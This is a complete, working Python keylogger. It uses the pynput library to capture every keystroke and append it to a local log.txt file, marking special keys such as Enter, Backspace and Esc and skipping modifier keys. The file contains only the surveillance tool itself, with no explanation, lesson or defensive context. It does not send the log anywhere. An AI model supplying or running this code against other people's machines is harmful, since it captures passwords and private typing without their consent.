from pynput import keyboard
import os

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
LOG_PATH = os.path.join(BASE_DIR, "log.txt")

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.shift_l,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_r, keyboard.Key.ctrl_l,
    keyboard.Key.alt,
    keyboard.Key.alt_r,
    keyboard.Key.alt_l,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}


def on_press(key):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write("[<]")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f" [{key}] ")


if __name__ == "__main__":
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()